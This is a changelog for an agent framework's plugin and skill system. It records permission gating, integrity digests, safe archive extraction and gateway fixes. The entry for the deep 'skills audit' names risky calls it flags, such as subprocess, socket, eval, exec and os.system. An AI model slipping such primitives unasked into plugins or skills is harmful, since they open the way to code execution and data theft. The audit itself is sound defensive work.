  `sync_skill_overlay` skips disabled skills and removes pristine workspace
  copies (agent-edited copies are preserved); `list`/`inspect` report the
  disabled flag.
- `skills diff <name>`: unified diff of installed `SKILL.md` vs the recorded
  local source (errors for remote/git sources).
- `skills audit --deep`: lightweight AST scan over `.py` files in skills
  (risky imports/calls such as subprocess/socket/eval/exec, os.system/popen),
  reported as warnings alongside existing validation/credential/symlink/
  duplicate checks.
- Docs/CLI/README updated; tests cover URL install/update, disable/enable +
  overlay pristine removal vs edited preservation, diff, deep audit, and CLI
  paths; full suite 1087 passed / 73 subtests.

## 0.142.0 (2027-01-02)

Skill-management alignment phase 1 (guarded self-review + library ops).

- Self-review guardrails: `create` is rejected for exact-name and
  near-duplicate skills across workspace + user library (same prefix or
  shared name token + similar description / high name ratio), forcing
  `patch` instead of silent overwrite; daily create quota
  `AGENT3_SKILL_DAILY_CREATES` (default 3, 0 = patch-only); review prompt now
  lists a full catalog (all skill names + descriptions) instead of only a few
  full excerpts and explicitly discourages behavior/style-rule skills; every
  applied create/patch appends to `~/.agent3/skills/.skill_ledger.jsonl`
  (0600, flock).
- New library operations in `core/skills.py` + `agent3 skills`:
  `list` (manifest status), `inspect <name>` (digest/source/files),
  `audit [name]` (static validation, credentials, symlinks, duplicate
  content/body, similar names; exit 1 on errors), `uninstall` (moves to
  `.archive/<name>-<ts>/`, recoverable), `restore`, `update <name>`
  (reinstall from recorded local source).
- Docs (`cli.md`, `config.md`, `harness2.md`, README) updated; tests cover
  guardrails/quota/ledger/catalog and CLI list/inspect/audit/update/
  uninstall/restore; full suite 1084 passed / 73 subtests.

## 0.141.0 (2027-01-02)

New builtin `youtube` plugin (`youtube_transcript` tool).

- Accepts an 11-char video id or watch/youtu.be/shorts/embed/live URLs;
  calls `YouTubeTranscriptApi().fetch(video_id, languages=...)` lazily so
  the plugin loads without the `agent3[youtube]` extra. Languages default
  `zh-Hans,zh-CN,zh,en`; optional `timestamps=True` prefixes `mm:ss` /
  `h:mm:ss`; `max_chars` (500..200000) truncates with a note; fetch errors
  become tool error strings. Registered `default_on=True` with a short
  prompt note; builtin plugins 29 → 30; docs/README updated; tests cover id
  parsing, fake fetching, timestamps, truncation and invalid input; full
  suite 1080 passed / 73 subtests.

## 0.140.0 (2027-01-02)

New builtin `documents` plugin (`read_document` tool).

- `read_document(path, max_chars=20000, max_pages=50)` extracts plain text
  from PDF (`pdfplumber`), DOCX (`python-docx`), PPTX (`python-pptx`),
  XLSX/XLSM (`openpyxl`) and common text files. Parsers import lazily, so
  the plugin loads without `agent3[documents]` and returns clear errors when
  a parser is missing. Page/sheet/slide counts and output characters are
  clamped; PDF pages get `--- Page N ---` headers, XLSX rows are TSV capped
  at 500/sheet, PPTX includes slide notes, DOCX includes tables.
- Registered `default_on=True` plus a short plugin prompt note; builtin
  plugins 28 → 29; README/docs/plugin table updated; packaging import map
  learns `docx`/`pptx`; new tests cover PDF/DOCX/PPTX/XLSX/text, truncation
  and error paths; full suite 1078 passed / 73 subtests.

## 0.139.0 (2027-01-02)

`plugins rollback` restores a previous installed-plugin backup.

- `plugin_store.rollback(name, backup=None)` picks the newest
  `.backups/<name>-*` directory (or an explicitly named one, validated to
  stay inside `.backups/`), re-validates its manifest (including digest),
  archives the current install as `<name>-<ts>-pre-rollback`, atomically
  restores the backup, and prunes to 3 backups. Preserves prior enabled
  state; missing backups / invalid names / invalid backup manifests raise
  ValueError. Never executes plugin code. CLI
  `agent3 plugins rollback <name> [--backup NAME] [--json]`.
- Docs/CLI updated; test covers update → rollback version/enabled/digest,
  pre-rollback archive, bad backup name, and no-backups error; full suite
  1075 passed / 73 subtests.

## 0.138.0 (2027-01-02)

Cap total plugin prompt injection.

- `build_system_prompt(..., plugin_prompts=...)` now limits the combined
  `## Plugin instructions` block to 12000 characters (load order preserved;
  the final prompt is truncated, later prompts dropped). Per-plugin
  `register_prompt` cap stays 4000. Prevents many installed plugins from
  bloating every system prompt.
- `PLAN.md` stops hardcoding a PID/version snapshot (use live commands;
  CHANGELOG is the release ledger); docs updated; test covers truncation;
  full suite 1074 passed / 73 subtests.

## 0.137.0 (2027-01-02)

Install plugins directly from remote archive URLs.

- `plugins install https://host/path/plugin.zip` (also `.tar.gz`/`.tgz`)
  downloads with a 30s timeout and 50MB cap, then uses the same safe
  extraction path as local archives (traversal/symlink/limits, wrapper dir
  auto-descend, `#subdir=` still supported). URL query strings are ignored
  when deriving the default plugin name; `source` is recorded so
  `plugins update` re-downloads the same URL.
- Docs/CLI updated; test monkeypatches urlopen and verifies enable/name/
  timeout; full suite 1073 passed / 73 subtests.

## 0.136.0 (2027-01-02)

Install plugins from local zip/tar.gz archives with safe extraction.

- `plugins install` now accepts local `.zip` / `.tar.gz` / `.tgz` files.
  Extraction rejects absolute/`..` paths, symlinks/hardlinks/non-regular
  members, caps at 2000 files and 50MB extracted, skips `__pycache__`/
  `.pyc`/`__MACOSX`, and auto-descends a single top-level wrapper dir
  (GitHub-style archives). `#subdir=` works after extraction; recorded
  `source` still allows `plugins update`.
- Auto-generated name handles archive suffixes (`foo.tar.gz` → `foo`);
  docs/CLI updated; test covers wrapped zip, tar.gz, and traversal rejection;
  full suite 1072 passed / 73 subtests.

## 0.135.0 (2027-01-02)

`agent3 doctor` now reports plugin health.

- New offline check `plugins`: counts builtin plugins (28) and installed
  entries; enabled but invalid installed plugins (bad manifest, missing entry,
  digest mismatch) → FAIL with names/errors; invalid disabled plugins → WARN;
  healthy → OK with `N builtin; M installed (K enabled)`. Static only —
  never executes plugin code. Doctor checks go 16 → 17.
- Docs (`docs/harness2.md` permissions list) synced; test covers OK and
  broken-enabled FAIL; full suite 1071 passed / 73 subtests.

## 0.134.0 (2027-01-02)

Plugin tools can opt into tool_search deferral.

- `PluginAPI.register_tool(..., deferred=True)` marks a tool for disclosure
  behind `tool_search` / `call_tool`. `load_plugin_tools(...,
  deferred_out=...)` reports deferred names; `DeepAgentsSubstrate._build_tools`
  keeps only names that actually survived collision checks and
  `_build_middleware` merges them into `last_deferred_tools` /
  `ToolSearchMiddleware` alongside the built-in deferred families.
- Docs/workspace plugin README updated; tests cover deferred collection and
  substrate wiring; full suite 1070 passed / 73 subtests.

## 0.133.0 (2027-01-02)

Plugin-provided system prompt instructions.

- New `PluginAPI.register_prompt(text)` (permission `prompt`, ≤4000 chars,
  non-empty) collects notes from loaded plugins. `load_plugin_tools(...
  prompts_out=...)` returns them; substrate stores `_plugin_prompts` per
  build and passes them to `build_agent`/`build_system_prompt`, which render
  a `## Plugin instructions` block before kanban/coding/memory context.
- Installed manifest permissions now allow `prompt` alongside tools/hooks/
  middleware/shell_backends; `HOOKS_NOTE` and workspace `plugin/README.md`
  document `api.register_prompt`. Builtin/workspace plugins unrestricted as
  before.
- Tests cover prompt validation, `prompts_out`, system-prompt rendering and
  substrate pass-through; full suite 1069 passed / 73 subtests.

## 0.132.0 (2027-01-02)

Expose middleware plugin API to the agent, Harness² surface, and workspace docs.

- `HOOKS_NOTE` now documents `api.register_middleware(mw, default_on,
  anchor)` with `after_security` / `after_budget` / `after_steering` and the
  invariant that plugin middleware always sits inside the core
  SecurityMiddleware. The runtime system prompt and the workspace seed
  `self/plugin/README.md` no longer describe only hooks/tools/shell backends.
- `DEEPAGENTS_SURFACE` plugin/README stub and `self/plugin/README.md` updated:
  middleware anchor section, reserved built-in tool names (`execute`,
  `read_file`, ...), and the four plugin layers
  (builtin/workspace/installed/external) including manifest permissions and
  `plugins` management commands. Harness² optimizer now sees the same
  workspace-plugin contract the runtime enforces.
- `docs/harness2.md` anchor list synced; tests assert the middleware API is
  documented in both prompt and surface stub; full suite 1068 passed /
  73 subtests.

## 0.131.0 (2027-01-02)

Installed plugin integrity digest + explicit rehash.

- `plugin_store.compute_digest()` (SHA-256 over installed files, excluding
  `plugin.json` and caches, symlinks rejected) is stored as manifest
  `digest` on install. `validate_manifest` recomputes it; mismatch makes the
  entry invalid (`digest mismatch`), `installed_entries()` reports
  `valid=false`, and an enabled-but-invalid installed plugin now logs a
  warning and is skipped by the loader instead of silently disappearing.
  `enable`/`disable` preserve the code digest; `update` reads the raw
  manifest (so a tampered install can be repaired from source).
- New `plugins rehash <name>` acknowledges intentional local edits by
  recomputing and storing the digest after the manifest/entry still validates.
- Docs updated; tests cover digest stability across enable/disable, tamper
  detection, rehash recovery, loader skip, and update repair; full suite 1067
  passed / 73 subtests.

## 0.130.0 (2027-01-02)

Plugin tools can no longer shadow deepagents built-in tools.

- New `DEEPAGENTS_BUILTIN_TOOL_NAMES` reserved set in substrate: `ls`,
  `read_file`, `write_file`, `edit_file`, `delete`, `glob`, `grep`, `execute`,
  `task`, `write_todos`, `compact_conversation`, async-task tools,
  `rubric_grader`. `_build_tools` seeds its collision set with these names, so
  any plugin (builtin/workspace/installed/external) registering one of them is
  skipped with the existing collision warning instead of duplicating/shadowing
  a core tool in the model schema.
- Docs updated; test covers a workspace plugin declaring an `execute` tool
  being rejected; full suite 1066 passed / 73 subtests.

## 0.129.0 (2027-01-02)

Plugin preflight: `plugins check --load-installed`.

- `agent3 plugins check --load-installed` executes enabled installed
  plugins' `register()` under the same manifest permission gates as the
  gateway (temporarily enabling the layer for this check), reports each
  loaded plugin's tools/hooks/middlewares/shell_backends counts, and treats
  an enabled valid plugin whose register() failed as an error (exit 1).
  Without the flag behavior is unchanged (static validation only).
- JSON output gains `installed_loaded`; docs updated. Tests cover successful
  load and a permissions-denied plugin failing preflight; full suite 1065
  passed / 73 subtests.

## 0.128.0 (2027-01-02)

Plugin install from a repository subdirectory (`source#subdir=path`).

- `plugin_store._split_source` / `_resolve_subdir`: supports
  `git-url#subdir=plugins/hello` and local `dir#subdir=...`; subdir must be a
  relative path inside the source and exist; traversal/empty/escaping forms
  are rejected. Stored manifest `source` keeps the original fragment so
  `plugins update` re-reads the same subdir.
- Auto-generated plugin name falls back to the subdir name when no
  `plugin.json` exists; explicit `--name` still wins.
- Docs updated (`docs/plugins.md`, `docs/cli.md`); tests cover install/update
  from subdir, auto-name, traversal rejection, missing subdir; full suite
  1064 passed / 73 subtests.

## 0.127.0 (2027-01-02)

Middleware pluginization batch 3: loop guard + `after_steering` anchor.

- New anchor `after_steering`: plugin middleware inserted after the
  `after_budget` group (progress → steering) and before core hooks/path/
  tool-search. Ordering stays `trace > security > coding_assist > budget >
  progress > steering > loopguard > hooks > path > tool_search`.
- New builtin plugin `loopguard` (`make_loop_guard_middleware` from
  `api.context["loop_guard"]`, `default_on=True`, anchor `after_steering`);
  core substrate no longer imports the loop-guard middleware builder. Guard
  object is still created in `build()` (exposed as `last_guard` and context
  `loop_guard`) so reset/stat semantics are unchanged.
- Builtin inventory is now 28. Docs/README/CHANGELOG updated; tests cover
  plugin kinds; full suite 1063 passed / 73 subtests.

## 0.126.0 (2027-01-02)

Plugin authoring scaffold + Harness² surface docs sync.

- `plugin_store.scaffold()` / CLI `agent3 plugins scaffold <name> [--dir]
  [--permissions] [--description] [--force]`: creates a minimal valid plugin
  package (`plugin.json`, `plugin.py`, `README.md`) with default `tools`
  permission; refuses non-plugin target overwrite; unknown permissions fail.
  Round-trip covered: scaffold → install → enable → loader gate → tool call.
- `docs/harness2.md` plugin row updated to the four layers
  (builtin/workspace/installed/external), manifest permissions, middleware
  anchors, and the Harness² boundary (only workspace `plugin/` is editable
  surface; builtin/installed/external are frozen).
- Docs (`docs/plugins.md`, `docs/cli.md`) updated; full suite 1063 passed /
  73 subtests.

## 0.125.0 (2027-01-02)

Plugin update with backup/rollback of the previous installation.

- `plugin_store.update(name)` reinstalls from the recorded `source`,
  preserves `enabled`, and backs up the existing directory to
  `$AGENT3_HOME/plugins/.backups/<name>-<timestamp>/` (keeps latest 3).
  Replacement is staged first; if the rename fails the backup is restored.
  Missing `source` raises.
- CLI `agent3 plugins update <name> [--json]`;
  `install --force` now also returns/records the backup path.
- Docs (`docs/plugins.md`, `docs/cli.md`) updated; tests cover update,
  preserved enabled state, backup contents, CLI update, and missing source;
  full suite 1062 passed / 73 subtests.

## 0.124.0 (2027-01-02)

Installed plugin manifest permissions are enforced (fail-closed).

- Manifest `permissions` is now a required list with allowed values
  `tools`, `hooks`, `middleware`, `shell_backends`; unknown permissions are
  rejected at install/load; install auto-generates `["tools"]` only for a
  bare `.py` source. Existing manifests without permissions fail validation
  (no installed plugins in production yet).
- `PluginAPI(permissions=...)` + `_require_permission()`: `register_tool`
  requires `tools`, `on()` requires `hooks`, `register_middleware` requires
  `middleware`, `register_shell_backend` requires `shell_backends`. Builtin /
  workspace / external layers keep `permissions=None` (unrestricted legacy
  contract); installed layer passes the manifest's declared set. A missing
  permission raises `PermissionError`, the plugin is skipped and a warning is
  logged.
- Docs updated; tests cover denied registration; full suite 1061 passed /
  73 subtests.

## 0.123.0 (2027-01-02)

Middleware pluginization batch 2: anchors + progress/steering plugins.

- `register_middleware(..., anchor="after_security"|"after_budget")`;
  `load_plugin_middleware_groups()` groups middleware by anchor. Substrate
  inserts `after_security` right after the security layer and `after_budget`
  right after `BudgetMiddleware`, preserving the previous ordering
  (`security > coding_assist > budget > progress > steering > loopguard >
  hooks > path > tool_search`, trace outermost).
- New builtin plugins `progress` (TurnProgress + TurnBudget from
  `api.context`, feature `progress`) and `steering` (SteeringQueue, feature
  `steering`); core `_build_middleware` no longer imports either directly.
  Substrate creates `_turn_budget` / `_loop_guard` in `build()` and exposes
  `progress`, `steering`, `budget` in the plugin context.
- Docs/README/plugin inventory updated (27 builtins). Tests: plugin kinds,
  anchor filtering; full suite 1060 passed / 73 subtests.

## 0.122.0 (2027-01-02)

Plugin install/manifest management + installed layer.

- New `core/plugin_store.py`: `plugin.json` manifest validation, installed
  directory `$AGENT3_HOME/plugins/<name>/`, install from local dir / single
  `.py` / git URL (shallow clone, regular files only, no symlinks, static
  entry validation without executing), enable/disable/uninstall/info, and
  `enabled` default **false**. Manifest requires valid name/version and a
  relative in-directory entry; builtin name collisions are refused.
- New untrusted `installed` plugin layer (precedence `builtin > workspace >
  installed > external`): loader reads enabled manifests only when
  `AGENT3_INSTALLED_PLUGINS=1`; `api.kind="installed"`, `trusted=False`.
  Hook/middleware/tool loading paths include the layer.
- CLI: `agent3 plugins install/enable/disable/uninstall/info`; `list` and
  `check` include installed entries. Docs updated (`docs/plugins.md`,
  `docs/cli.md`, README).
- Tests: install/enable/gate/uninstall, builtin-collision/bad-entry rejection,
  CLI flow, loader gating; full suite 1060 passed / 73 subtests.

## 0.121.1 (2027-01-02)

- Lifecycle notices: treat stale WeChat iLink context-token failures
  (`WeixinAPIError` ret=-2 / ret=-14 or "prepare failed") as an expected
  skipped delivery, logged once at INFO without a traceback; unexpected
  channel delivery errors still log with `exc_info=True`. Applies to both
  shutdown/online broadcasts and interrupted-turn notices. The single-line
  channel warning from `octop_gateway` remains as upstream telemetry.
- Tests: `test_weixin_stale_token_lifecycle_notice_has_no_traceback`;
  full suite 1057 passed / 73 subtests.

## 0.121.0 (2027-01-02)

Plugin-first batch 6: middleware plugin API; coding_assist middleware moves
to a builtin plugin.

- `PluginAPI.register_middleware(middleware, default_on=False, feature=None)` +
  `load_plugin_middlewares(...)`; loaded middleware is inserted **inside**
  SecurityMiddleware (right after the security layer) so a plugin cannot widen
  policy. `DeepAgentsSubstrate` caches `_plugin_features` / `_plugin_context`
  once in `_build_tools` and reuses them for both tools and middleware.
- New builtin plugin `coding_assist` registers `make_coding_assist_middleware`
  with `default_on=True` + `feature="coding_assist"`; core `_build_middleware`
  no longer imports it directly.
- Tests: plugin middleware default-on/feature filter; builtin plugin inventory
  includes coding_assist; full suite 1056 passed / 73 subtests.

## 0.120.0 (2027-01-02)

Plugin system contract docs + self-check CLI.

- New `docs/plugins.md` (added to `mkdocs.yml` nav): layer precedence,
  `register(api)`, `register_tool/register_shell_backend/on`, feature/default
  semantics, `api.features` + `api.feature_enabled`, `api.context` keys, the
  full builtin inventory (24 plugins) and CLI validation.
- `agent3 plugins list [--workspace DIR] [--json]` (static inventory) and
  `agent3 plugins check [--workspace DIR] [--json]` (loads all builtins with
  every feature off — no MCP/network side effects — verifies each registers
  as trusted builtin; optional workspace static validation). `validate`
  unchanged. `docs/cli.md` updated.
- Tests: CLI list/check JSON + failure path; docs nav checks;
  full suite 1055 passed / 73 subtests.

## 0.119.0 (2027-01-02)

Plugin-first batch 5: host context injection; clarify/memory/code_exec/delegate
move to builtin plugins. `_build_tools` no longer constructs any built-in tool
family itself (only caller-supplied `extra_tools` and plugin-loaded tools).

- `PluginAPI` gains `context` (passed through `load_plugin_tools(..., context=)`
  / `load_plugin_apis` → builtin/workspace/external). Substrate supplies
  `clarifier`, `memory_bank`, `code_exec_policy` and `delegate_factory`;
  features add `memory`, `code_exec` (`code_exec and security != "strict"`) and
  `delegate`.
- New builtin plugins: `clarify` (clarifier callback; no-channel notice
  preserved), `memory` (ensure_bank + make_memory_tools(bank_id, workspace)),
  `code_exec` (policy_holder), `delegate` (factory returns None when depth
  exhausted / subagents off). Each checks `feature_enabled` before building;
  all register `default_on=True` with `feature="memory"/"code_exec"/"delegate"`
  or no feature (`clarify`).
- Tests: plugin context forwarding + builtin clarify context clarifier;
  full suite 1054 passed / 73 subtests.

## 0.118.0 (2027-01-02)

Plugin-first batch 4: workspace tool families move to builtin plugins.

- New builtin plugins `todo`, `processes`, `kanban`, `patch_tool` register
  `todo_*`, `process_*`, `kanban_*` and `patch` with `default_on=True`; the
  `kanban` / `patch_tool` plugins check their feature flags in `register()`
  and skip construction when `kanban=False` / `coding_assist=False`, and all
  workspace plugins no-op with `api.workspace is None`.
- `DeepAgentsSubstrate._build_tools` now only builds core tools directly:
  memory bank, clarify, execute_code (policy holder + security gate) and
  delegate (substrate callbacks). Workspace families arrive via plugins, so
  tool order is plugin load order; affected assertions compare exact name
  sets/counts instead of fixed order.
- Tests: plugin kinds include the new builtins; helper workspace tests
  adjusted; full suite 1052 passed / 73 subtests.

## 0.117.0 (2027-01-02)

Plugin-first batch 3: feature-aware plugin registration + MCP migration.

- `PluginAPI` now receives the substrate feature map (`features=`) and exposes
  `feature_enabled(feature, default=True)`; `load_plugin_tools` threads its
  `features` dict through `load_plugin_apis` into builtin/workspace/external
  plugins so a `register()` can skip expensive work before building tools.
- New builtin plugin `mcp.py`: guards `make_mcp_tools()` with
  `feature_enabled("mcp_servers", default=False)`, so `mcp_servers=False`
  never reads `mcp.json` or contacts servers; tools keep the previous
  `default_on=True` / `mcp_servers` behavior. `DeepAgentsSubstrate._optional_tools`
  is now an empty compatibility shim (all optional tool families are plugins).
- Tests: mcp plugin skips discovery when off and builds when on; full suite
  1052 passed / 73 subtests.

## 0.116.0 (2027-01-02)

Plugin-first batch 2: core optional tool families move to builtin plugins.

- New builtin plugins register `web` (`web_search` / `web_extract`),
  `a2a_client` (`a2a_peers` / `a2a_discover` / `a2a_call`), `cognition`
  (`cognition_*`), `worldgraph` (`world_*`) and `workflow` (`workflow_*`) with
  `default_on=True` + feature flags, so `web/a2a_client/cognition/worldgraph/
  workflow=False` still hides each family.
- `DeepAgentsSubstrate._optional_tools` now only keeps `mcp` (left in core:
  MCP server discovery must not run when `mcp_servers=False` and the current
  plugin API has no pre-registration feature filter); every other optional
  family is supplied by builtin plugins.
- Tests: plugin kinds + feature-gated plugin loading; targeted 64 passed.

## 0.115.0 (2027-01-02)

Plugin-first batch 1: media tool families move into builtin plugins.

- New builtin plugins `src/agent3/builtin_plugins/{vision,tts,imagegen,stt,video}.py`
  register `vision_analyze`, `text_to_speech`, `generate_image`,
  `transcribe_audio`, `generate_video` via `api.register_tool(default_on=True,
  feature="<family>")`. `DeepAgentsSubstrate._optional_tools` no longer
  imports these five factories directly; the plugin loader supplies them and
  the feature map (`vision/tts/imagegen/stt/video`) still hides a family when
  its flag is False. Behavior is unchanged by default.
- Tests: `test_plugin_kinds.py` checks the new builtin names and feature-gated
  loading; full suite 1051 passed / 73 subtests.

## 0.114.1 (2027-01-02)

- Early acknowledgement (`收到，正在处理…`) is now **off by default**
  (`AGENT3_ACK_SECONDS=0`): with the previous 3s default it fired on nearly
  every normal QQ turn, adding a redundant bubble before the real answer.
  Opt in per deployment via `AGENT3_ACK_SECONDS=N` when a channel needs it.
- Production `agent3-gateway.env` heartbeat override removed (back to the
  180s default / Hermes parity); the 60s experiment was too chatty.
  Backup: `/data/backups/agent3-gateway.env.20270102-063211.bak` (0600).
  Tests: `test_progress_snapshot_format_and_env` checks the new default.

## 0.114.0 (2027-01-02)

P2 latency & feedback, batch 3 — tool batching nudge.

- Observation before the change: after the read-only gate fix, recent QQ
  turns shifted toward `execute_code` (e.g. turn 91: 20 execute_code + 2
  execute; turn 88: 5 execute + 4 execute_code), but exploratory turns still
  burned 20+ single-tool round-trips (turn 91: 26 tools / 49.9s). Tool choice
  guidance exists in the prompt; the missing piece was a mid-turn reminder
  once the agent falls into one-tool-per-step probing.
- `ProgressMiddleware` now injects one `HumanMessage` batching reminder per
  turn after 4 consecutive single-tool inspection steps (`execute`,
  `execute_code`, `read_file`, `grep`, `glob`, `ls`, `search_files`,
  `web_search`), asking to combine independent checks into one `execute_code`
  script or one `execute` chain. Only once per turn; mutating/sequential
  tool sequences (`write_file`, `patch`, ...) do not trigger it. Test:
  `test_progress_middleware_injects_batch_nudge_once`.
- Docs: no env var; delivery via the structured middleware trace.

## 0.113.1 (2027-01-02)

- Gateway shutdown now calls `tools.code_exec.shutdown_kernels()` via
  `_abort_inflight_for_shutdown`: a persistent `execute_code` kernel child
  survives after its turn ends (normal state), and the old gateway left it
  orphaned on restart, which also tripped the pre-restart "no child processes"
  gate. Clean shutdown closes idle kernels; a dead kernel is recreated on the
  next `execute_code` call. Test:
  `test_shutdown_aborts_turn_and_closes_code_kernels`.

## 0.113.0 (2027-01-02)

P2 latency & feedback, batch 2.

- Compaction summarisation now runs independent chunks concurrently (up to 4
  workers with per-worker `contextvars` copies for trace/session attribution)
  and folds the partial summaries with one short merge call. Long sessions
  previously paid serial summarisation calls on the next reply's critical path
  (observed: 313 messages / 291k chars → 2 serial calls, 7.1s). Tests:
  `test_summarise_parallel_chunks_then_merges` (3 chunks + 1 merge).
- Production `agent3-gateway.env` sets `AGENT3_HEARTBEAT_SECONDS=60` so
  long-running QQ turns push progress every minute instead of every 3 minutes
  (combined with the 3s early ack); backup at
  `/data/backups/agent3-gateway.env.20270102-060919.bak` (0600).

## 0.112.1 (2027-01-02)

- Fix `/rollback` checkpoint pruning after a turn-counter reset: pruning used to
  sort checkpoint directory names (turn prefix first), so a new `0001-...`
  checkpoint was deleted immediately in a long-lived session that already had
  `0158-...` snapshots. Prune by the checkpoint `ts` metadata (fallback mtime).
  Exposed by the first real turn after v0.112.0: checkpoint event showed 330
  files (down from 6164 after the ephemeral-dir fix), but the directory was
  gone because it sorted first. Test:
  `test_checkpoint_prune_keeps_newest_after_turn_reset`.

## 0.112.0 (2027-01-02)

P2 latency & feedback, batch 1.

- `agent3 metrics` adds a `by_channel` rollup (text + JSON): sessions are
  grouped by channel (`qq-main`, `a2a:<peer>`, `serve`, ...) with turns,
  errors, tool calls, cost and p50/p95/max latency. The mixed gateway average
  no longer hides which channel is slow.
- Workspace fingerprint and `/rollback` checkpoints skip pytest/cache churn
  (`pytest-of-*`, `.pytest_cache`, `.mypy_cache`, `.ruff_cache`, `__pycache__`,
  `*.pyc`). A long-lived QQ workspace had a 59 MB `pytest-of-root` tree that
  was copied on every turn; measured `copytree` 0.76s → 0.03s and checkpoint
  size/files drop accordingly.
- Early acknowledgement: the gateway posts one `收到，正在处理…` message when
  a turn has not emitted answer tokens after `AGENT3_ACK_SECONDS` (default
  3.0s, `0` disables), covering the silent pre-model/compaction/tool window
  of 5–27s real QQ turns (QQ C2C streaming still delivers the final answer in
  its own bubble).
- Tests: `test_metrics_groups_by_channel`,
  `test_checkpoint_and_fingerprint_skip_ephemeral_dirs`,
  `test_gateway_streaming_pushes_early_ack_once`; full suite 1047 passed, 73
  subtests.

## 0.111.2 (2027-01-02)

- Fix inbound file prompt guidance: it told the agent to use `read_file`,
  but `read_file` is rooted at the session virtual workspace and cannot read
  the absolute `sessions/<id>/files/...` path (real QQ .txt/.pdf inbound
  exposed this). Guidance now points to `execute` / `execute_code` and notes
  PDF parsing via `pdfplumber`.
- Test: `tests/test_media_inbound.py` asserts the new guidance.
- Verified on real QQ file + PDF inbound (markers
  `AGENT3_FILE_INBOUND_TEST_20270102` and `AGENT3_PDF_INBOUND_TEST_20270102`).

## 0.111.1 (2027-01-02)

- Fix checkpoint creation failing with `Too many levels of symbolic links` when
  the session workspace contains a symlink loop (e.g. pytest tmp dirs): copy
  workspace symlinks as symlinks (`shutil.copytree(..., symlinks=True)`) instead
  of following them. Exposed by a real QQ voice turn on a long-lived session
  whose workspace contained pytest loop symlinks.
- Test: `test_checkpoint_handles_symlink_loop`; full suite 1044 passed, 73
  subtests.

## 0.111.0 (2027-01-02)

Auto-discover profile-owned gateway channels.

- `cmd_gateway` scans `profiles/*/gateway.yaml` (or `gateway.yml`) at startup
  and builds profile processors + `ProfileRouterProcessor` for those profiles,
  even when no `profile_routes` or A2A peer profiles exist. Their channels are
  merged into the gateway config and routed by channel id, so a profile with
  its own bot token can be served without a route entry; duplicate channel
  ids or reused bot tokens/secrets still abort startup.
- Tests: CLI auto-discovers a profile `gateway.yaml` channel with no
  `profile_routes`; full suite 1043 passed, 73 subtests.

## 0.110.0 (2027-01-02)

A2A peer profile routing works without `profile_routes`.

- `cmd_gateway` now loads peer-token config at startup and builds profile
  processors + `ProfileRouterProcessor` for every profile referenced by an A2A
  peer `profile` entry (when no `profile_routes` exist, or alongside them).
  Previously a gateway with no `profile_routes` mounted A2A on the bare base
  processor, so peer-profile tasks failed with "no profile router".
  Missing peer-referenced profiles log a startup warning and their peer tasks
  fail closed; configured `profile_routes` missing profiles still abort startup.
- Tests: CLI builds router for A2A peer profile with no profile_routes;
  full suite 1042 passed, 73 subtests.

## 0.109.2 (2027-01-02)

- `profile install` now refuses to create a new profile whose default memory
  bank is owned by another profile or retired from a deleted profile (same
  guard as `profile create`); `--force` on an existing profile keeps its bank.
- Hindsight session search treats a missing bank (404 / NotFound) as a debug
  condition instead of logging a full warning traceback, since new profiles
  legitimately query before their first write.
- Full suite 1041 passed, 73 subtests.

## 0.109.1 (2027-01-02)

- `profile create --env-file FILE` copies a deployment gateway env into
  `<profile>/gateway.env` (0600) and rewrites `AGENT3_MEMORY_BANK` to the new
  profile's bank; missing source fails before creating the profile directory.
  Useful when cloning from the default home, which has no local gateway.env in
  the systemd deployment. Test added; full suite 1040 passed, 73 subtests.

## 0.109.0 (2027-01-02)

A2A peer -> profile routing.

- `a2a_peer_tokens.json` peer entries (and inline JSON) may now carry
  `{"token": "...", "profile": "work"}`; A2A `SendMessage` for that peer runs on
  the named profile processor (`ProfileRouterProcessor.run_turn_for_profile`)
  so memory bank, skills, sandbox/env overrides and session dirs are the
  profile's; session key remains `a2a:<peer>:<contextId>`. Missing profile or a
  processor without profile support fails the task (no silent fallback to base).
  Invalid profile names fail config load closed.
- Tests: alice routed to `work`, bob falls back to base, peer task isolation
  retained; full suite 1039 passed, 73 subtests.

## 0.108.0 (2027-01-02)

- Added `profile migrate-identity OLD NEW` for legacy renames: clones the old
  Hindsight bank (memories + sessions) into the new profile's bank, waits for
  the server-side clone operation, then deletes the old bank. Idempotent when
  the source bank is gone; reports "already preserved" for renames from
  v0.107.0+ (bank kept in place). `infra/hindsight_banks.migrate_bank`.
- Tests cover failed migration/retry, preserved rename no-op, unknown target;
  full suite 1038 passed, 73 subtests.

## 0.107.0 (2027-01-02)

Profile identity lifecycle: keep memory bank across rename, retire on delete.

- `profile rename` keeps the profile's `memory_bank` unchanged and records
  `previous_names` in `profile.yaml`; memories and Hindsight sessions stay
  visible without a bank migration (previously the bank was renamed and data
  was orphaned).
- `profile create` refuses a memory bank already owned by another profile or
  recorded as retired; `--memory-bank BANK` selects a free bank. `profile
  import` falls back to `agent3-<new-name>` when the source bank is occupied
  or retired.
- `profile delete` records the bank in `retired_banks.json` (0600) so
  recreating the same name cannot silently inherit old memories/sessions;
  `--purge-memory` or the new `profile purge-identity <name>` deletes the
  bank from Hindsight via `infra/hindsight_banks.delete_bank` (failure keeps
  the tombstone for retry; purge is idempotent).
- Tests: rename preservation + collision refusal + retire/refuse/failed
  purge/retry/purge flag; full suite 1037 passed, 73 subtests.

## 0.106.1 (2027-01-02)

- `hindsight_sessions.search` now filters fallback rows whose snippet does not contain
  all whitespace-separated query terms (case-insensitive). Hindsight can return
  low-score unrelated turns from the same bank for a non-matching query; this keeps
  `session_search` semantics and lets it fall back to local transcript scanning
  instead of showing wrong conversations as hits. New adapter test; full suite
  1035 passed, 73 subtests.

## 0.106.0 (2027-01-02)

Simplify profile memory isolation: shared Hindsight, logical bank isolation.

- Removed the optional per-profile Hindsight physical isolation keys
  (`hindsight_port` / `hindsight_data_dir` / `hindsight_url` /
  `hindsight_embedded`) from profile processing and docs. Single-host
  deployments do not need a second embedded Hindsight process; physical
  separation buys nothing against an operator who can read the host anyway.
- Documented the actual boundary: shared Hindsight server/data dir, with
  per-profile `memory_bank` (default `agent3-<name>`), per-profile runs/skills
  dirs, routed recall/retain/session append/search bound to the profile bank,
  and `session_search` not scanning global gateway/a2a dirs for routed
  profiles.
- Tests: replaced physical-isolation tests with distinct memory bank/output/
  skills dirs across two profiles and `session_search` bound-bank test; full
  suite 1035 passed, 73 subtests.

## 0.105.0 (2027-01-02)

A2A per-peer bearer tokens + peer isolation.

- `a2a_peer_tokens.json` (home, 0600) or `AGENT3_A2A_PEER_TOKENS`
  (inline JSON / path), `AGENT3_A2A_PEER_TOKENS_FILE`, CLI
